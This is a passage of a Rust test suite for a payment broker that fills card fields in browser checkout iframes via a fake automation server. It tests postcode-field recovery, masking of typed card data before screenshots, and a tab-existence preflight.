            tab_id: TAB,
            fields: &fields,
            card: &card,
        })
        .await?;

    assert_eq!(
        fake.count_route("GET /tabs/:id/snapshot"),
        1,
        "one snapshot finds both matches: {:?}",
        fake.routes()
    );

    // Every iframe-scoped "Postcode" textbox gets the vaulted billing postcode,
    // in keyboard mode, addressed by the *snapshot's* refs.
    let recovered = typed(&fake, &postcode);
    assert_eq!(
        recovered
            .iter()
            .map(|body| (body["ref"].clone(), body["mode"].clone()))
            .collect::<Vec<_>>(),
        vec![
            (json!("e9"), json!("keyboard")),
            (json!("e10"), json!("keyboard")),
        ],
        "every match is filled, in snapshot order"
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        3 + 2,
        "three declared fields plus two recovered: {:?}",
        fake.routes()
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/evaluate"),
        0,
        "the recovery never uses evaluate (ADR 0005)"
    );
    Ok(())
}

#[tokio::test]
async fn recovery_is_skipped_when_the_agent_declared_a_postcode() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_snapshots(vec![progressive_snapshot(&["e9"])]);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let mut fields = ref_fields();
    fields.push(FieldSpec::Ref {
        r#ref: "e5".to_string(),
        field_kind: FieldKind::BillingPostcode,
    });

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields,
            card: &card,
        })
        .await?;

    assert_eq!(
        fake.count_route("GET /tabs/:id/snapshot"),
        0,
        "a declared postcode means there is nothing to recover: {:?}",
        fake.routes()
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        4,
        "exactly the declared fields are typed: {:?}",
        fake.routes()
    );
    Ok(())
}

#[tokio::test]
async fn recovery_match_miss_proceeds_to_the_submit_click() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_snapshots(vec![postcode_free_snapshot()]);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let fields = ref_fields();
    let postcode = card.fields().billing_postcode.to_string();

    let outcome = engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields,
            card: &card,
        })
        .await;

    assert!(outcome.is_ok(), "a match-miss never fails the fill");
    assert_eq!(
        fake.count_route("GET /tabs/:id/snapshot"),
        2,
        "one snapshot plus one re-snapshot, then give up: {:?}",
        fake.routes()
    );
    assert!(
        typed(&fake, &postcode).is_empty(),
        "no postcode is typed on a miss: {:?}",
        fake.routes()
    );

    // The design's rule: on a miss, proceed — the click's own validation is
    // the judge (in-frame alert lines surface in the result screenshot).
    engine
        .click_submit(PaymentId::new(), TAB, &FieldTarget::Ref("e4".to_string()))
        .await?;
    assert_eq!(
        fake.count_route("POST /tabs/:id/click"),
        1,
        "the fill proceeds to the submit click: {:?}",
        fake.routes()
    );
    Ok(())
}

#[tokio::test]
async fn recovery_resnapshots_once_after_a_short_settle() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    // The provider has not mounted the field on the first look (the PAN was
    // only just typed), so the engine re-snapshots and uses the fresh ref.
    fake.set_snapshots(vec![
        postcode_free_snapshot(),
        progressive_snapshot(&["e31"]),
    ]);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let fields = ref_fields();
    let postcode = card.fields().billing_postcode.to_string();

    engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &fields,
            card: &card,
        })
        .await?;

    assert_eq!(
        fake.count_route("GET /tabs/:id/snapshot"),
        2,
        "one re-snapshot after the short settle: {:?}",
        fake.routes()
    );
    assert_eq!(
        typed(&fake, &postcode)
            .iter()
            .map(|body| body["ref"].clone())
            .collect::<Vec<_>>(),
        vec![json!("e31")],
        "the recovery uses the ref from the second snapshot, never a stale one"
    );
    Ok(())
}

#[tokio::test]
async fn one_failed_recovery_type_does_not_block_the_other_matches() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_snapshots(vec![progressive_snapshot(&["e9", "e10"])]);
    // Indices 0-2 are the declared fields; 3 is the first recovered ref.
    fake.set_fail_type_index(Some(3));
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let postcode = card.fields().billing_postcode.to_string();
    let payment_id = PaymentId::new();

    let outcome = engine
        .fill_fields(FillRequest {
            payment_id,
            tab_id: TAB,
            fields: &ref_fields(),
            card: &card,
        })
        .await;

    assert!(outcome.is_ok(), "a failed recovery /type is not fatal");
    assert_eq!(
        typed(&fake, &postcode)
            .iter()
            .map(|body| body["ref"].clone())
            .collect::<Vec<_>>(),
        vec![json!("e9"), json!("e10")],
        "the remaining matches are still attempted"
    );

    // Only the ref that landed is remembered for masking.
    engine
        .capture_masked_result(payment_id, TAB, &ref_fields())
        .await?;
    let masked: Vec<Value> = fake
        .requests()
        .into_iter()
        .filter(|seen| seen.route() == "POST /tabs/:id/type")
        .filter(|seen| seen.body.get("text").and_then(Value::as_str) == Some("••••••••••••••••"))
        .map(|seen| seen.body["ref"].clone())
        .collect();
    assert_eq!(
        masked,
        vec![json!("e1"), json!("e2"), json!("e3"), json!("e10")],
        "declared refs plus the one recovered ref that landed"
    );
    Ok(())
}

#[tokio::test]
async fn recovered_postcode_refs_are_masked_before_the_result_screenshot() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_snapshots(vec![progressive_snapshot(&["e9", "e10"])]);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;
    let payment_id = PaymentId::new();

    engine
        .fill_fields(FillRequest {
            payment_id,
            tab_id: TAB,
            fields: &ref_fields(),
            card: &card,
        })
        .await?;

    // The capture only knows the *declared* fields; the recovered refs come
    // from the engine's own record of what it typed (US-10, AGENTS.md rule 4).
    engine
        .capture_masked_result(payment_id, TAB, &ref_fields())
        .await?;

    let routes = fake.routes();
    let shot_at = routes
        .iter()
        .position(|route| route == "GET /tabs/:id/screenshot")
        .ok_or("no screenshot")?;
    let masked: Vec<(usize, Value)> = fake
        .requests()
        .into_iter()
        .enumerate()
        .filter(|(_, seen)| seen.route() == "POST /tabs/:id/type")
        .filter(|(_, seen)| {
            seen.body.get("text").and_then(Value::as_str) == Some("••••••••••••••••")
        })
        .map(|(index, seen)| (index, seen.body["ref"].clone()))
        .collect();
    for r#ref in ["e9", "e10"] {
        assert!(
            masked
                .iter()
                .any(|(index, target)| *index < shot_at && *target == json!(r#ref)),
            "the recovered field {ref} is masked before the capture: {routes:?}"
        );
    }
    // The mask is the select-all + placeholder pair, exactly like a declared
    // ref field — keyboard mode appends, so select-all is what makes it replace.
    let presses = fake.count_route("POST /tabs/:id/press");
    assert_eq!(
        presses,
        3 + 2,
        "one select-all per masked ref, declared and recovered: {routes:?}"
    );

    // The record is consumed: a second capture (or a containment) must not try
    // to mask a ref whose field the provider may already have discarded.
    let before = fake.count_route("POST /tabs/:id/type");
    engine
        .capture_masked_result(payment_id, TAB, &ref_fields())
        .await?;
    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        before + 3,
        "only the declared refs are masked a second time"
    );
    Ok(())
}

#[tokio::test]
async fn snapshot_transport_failure_does_not_abort_the_fill() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    fake.set_fail_snapshot(true);
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    let card = card()?;

    let outcome = engine
        .fill_fields(FillRequest {
            payment_id: PaymentId::new(),
            tab_id: TAB,
            fields: &ref_fields(),
            card: &card,
        })
        .await;

    assert!(
        outcome.is_ok(),
        "a snapshot that cannot be taken is not a fill failure"
    );
    assert_eq!(
        fake.count_route("POST /tabs/:id/type"),
        3,
        "every declared field was typed exactly once: {:?}",
        fake.routes()
    );
    assert_eq!(
        fake.count_route("GET /tabs/:id/snapshot"),
        2,
        "the bound is respected: two attempts then give up"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// The request-time tab preflight (ADR 0012)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn tab_exists_matches_the_id_in_the_listing() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;

    fake.set_tabs(vec![TAB.to_string()]);
    assert!(engine.tab_exists(TAB).await?, "a tab in the listing exists");

    fake.set_tabs(vec!["22222222-2222-2222-2222-222222222222".to_string()]);
    assert!(
        !engine.tab_exists(TAB).await?,
        "a well-formed listing without the id is a positive not-found"
    );

    fake.set_tabs(Vec::new());
    assert!(
        !engine.tab_exists(TAB).await?,
        "an empty listing (idle-reaped tab) is a positive not-found"
    );
    Ok(())
}

#[tokio::test]
async fn tab_exists_sends_the_configured_user_id() -> TestResult<()> {
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    fake.set_tabs(vec![TAB.to_string()]);

    engine.tab_exists(TAB).await?;

    // The listing is scoped by userId (spike: an unscoped listing is empty), so
    // getting this wrong would report every tab as missing.
    assert_eq!(
        fake.count_route("GET /tabs"),
        1,
        "one listing call per preflight: {:?}",
        fake.routes()
    );
    let seen = fake
        .requests()
        .into_iter()
        .find(|seen| seen.route() == "GET /tabs")
        .ok_or("no GET /tabs on the wire")?;
    assert_eq!(
        seen.body["query"]["userId"],
        json!("jamie"),
        "the preflight asks about the broker's own user: {:?}",
        seen.body
    );
    Ok(())
}

#[tokio::test]
async fn an_unreadable_listing_is_an_error_not_a_rejection() -> TestResult<()> {
    // ADR 0012: only a listing this client understood may become a 400. A
    // camofox blip has to surface as an error (which the engine proceeds
    // through), never as `Ok(false)`.
    let fake = Arc::new(Fake::default());
    let (engine, _client) = engine(&start(Arc::clone(&fake)).await?)?;
    fake.set_fail_tabs(true);

    let outcome = engine.tab_exists(TAB).await;

    assert!(
        outcome.is_err(),
        "a 500 from the listing is \"could not tell\", not \"not found\""
    );
    assert_eq!(fake.count_route("GET /tabs"), 1, "no retry on the wire");
    Ok(())
}
